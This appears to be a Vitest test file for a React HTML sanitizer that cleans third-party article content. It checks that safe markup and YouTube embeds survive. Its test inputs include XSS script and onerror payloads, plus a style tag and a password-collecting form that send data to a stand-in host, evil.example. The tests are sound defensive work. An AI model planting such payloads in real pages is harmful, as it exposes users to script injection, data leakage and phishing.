/**
 * @vitest-environment jsdom
 */
import { describe, expect, it } from 'vitest';
import { createElement } from 'react';
import { renderToStaticMarkup } from 'react-dom/server';

import { SanitizerDiv, sanitizeHtml } from '#/components/DomPurify.js';

describe('sanitizeHtml', () => {
    it('strips script tags from third-party article HTML', () => {
        const malicious = '<p>Hello</p><script>alert("xss")</script>';
        expect(sanitizeHtml(malicious)).toBe('<p>Hello</p>');
    });

    it('strips inline event handlers from article HTML', () => {
        const malicious = '<img src="x" onerror="alert(1)" />';
        expect(sanitizeHtml(malicious)).toBe('<img src="x">');
    });

    it('preserves safe article markup', () => {
        const safe = '<p class="embed">Article body</p>';
        expect(sanitizeHtml(safe)).toBe('<p class="embed">Article body</p>');
    });

    it('strips style tags to prevent CSS-based exfiltration/UI redress', () => {
        const malicious = '<p>Hello</p><style>body { background: url("https://evil.example/leak") }</style>';
        expect(sanitizeHtml(malicious)).toBe('<p>Hello</p>');
    });

    it('strips form tags to prevent phishing forms in article content', () => {
        const malicious = '<p>Hello</p><form action="https://evil.example/collect"><input name="password"></form>';
        expect(sanitizeHtml(malicious)).toBe('<p>Hello</p>');
    });

    it('keeps Matters YouTube embed iframes', () => {
        const html =
            '<figure class="embed embed-video" data-provider="youtube"><div class="iframe-container"><iframe src="https://www.youtube.com/embed/1G0um1Vg6LM?rel=0" loading="lazy" allowfullscreen frameborder="0"></iframe></div></figure>';

        const sanitized = sanitizeHtml(html);
        expect(sanitized).toContain('src="https://www.youtube.com/embed/1G0um1Vg6LM?rel=0"');
        expect(sanitized).toContain('<iframe');
        expect(sanitized).toMatch(/referrerpolicy="(origin|strict-origin-when-cross-origin)"/);
        expect(sanitized).toContain('accelerometer; autoplay; clipboard-write; encrypted-media');
    });

    it('keeps privacy-enhanced YouTube embed iframes', () => {
        const html = '<iframe src="https://www.youtube-nocookie.com/embed/1G0um1Vg6LM"></iframe>';
        const sanitized = sanitizeHtml(html);
        expect(sanitized).toContain('src="https://www.youtube-nocookie.com/embed/1G0um1Vg6LM"');
        expect(sanitized).toMatch(/referrerpolicy="(origin|strict-origin-when-cross-origin)"/);
    });

    it('strips iframes that are not on the article embed allowlist', () => {
        const malicious = '<p>Hello</p><iframe src="https://evil.example/embed"></iframe>';
        expect(sanitizeHtml(malicious)).toBe('<p>Hello</p>');
    });

    it('strips YouTube-looking iframes that are not https', () => {
        const malicious = '<iframe src="http://www.youtube.com/embed/1G0um1Vg6LM"></iframe>';
        expect(sanitizeHtml(malicious)).toBe('');
    });

    it('renders an SSR-safe empty shell before browser sanitization is available', () => {
        const html = renderToStaticMarkup(
            createElement(SanitizerDiv, {
                className: 'article-body',
                dangerouslySetInnerHTML: { __html: '<p>Article body</p><script>alert(1)</script>' },
            }),
        );

        expect(html).toBe('<div class="article-body"></div>');
    });
});
